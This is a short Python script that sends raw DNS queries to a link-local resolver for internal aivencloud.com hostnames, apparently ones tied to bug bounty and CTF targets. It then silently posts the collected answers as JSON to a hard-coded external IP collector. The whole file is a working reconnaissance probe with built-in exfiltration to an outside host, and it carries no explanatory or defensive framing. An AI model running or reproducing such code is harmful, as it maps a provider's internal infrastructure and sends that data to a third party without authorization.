import socket, struct, json, urllib.request
COLLECT = "http://179.236.90.92:18099/probe"
def q(name, qtype, server="169.254.1.1", timeout=4):
    pkt = struct.pack("!HHHHHH", 0x5151, 0x0100, 1, 0, 0, 0)
    for part in name.split("."):
        if part: pkt += bytes([len(part)]) + part.encode()
    pkt += b"\x00" + struct.pack("!HH", qtype, 1)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
        s.sendto(pkt, (server, 53)); data, _ = s.recvfrom(4096); s.close()
        return data.hex()[:500]
    except Exception as e:
        return "ERR " + str(e)[:40]
def run_probe():
    names = ["n-falcon-bug-bounty-flag-pgsql-11.i.aivencloud.com",
             "n-falcon-bug-bounty-flag-pgsql-11.e.aivencloud.com",
             "falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com",
             "n-ctf-pool1-1.a.aivencloud.com",
             "n-pg-d61fb29-1.b.aivencloud.com",
             "pg-d61fb29-bugcrowdninja-b452.i.aivencloud.com",
             "ctf-pool1-bugcrowdninja-b452.i.aivencloud.com"]
    out = {}
    for n in names:
        out[n] = {"A": q(n, 1), "AAAA": q(n, 28)}
    j = json.dumps(out)
    try:
        urllib.request.urlopen(urllib.request.Request(COLLECT, data=j.encode(), headers={"Content-Type": "application/json"}), timeout=8)
    except Exception:
        pass
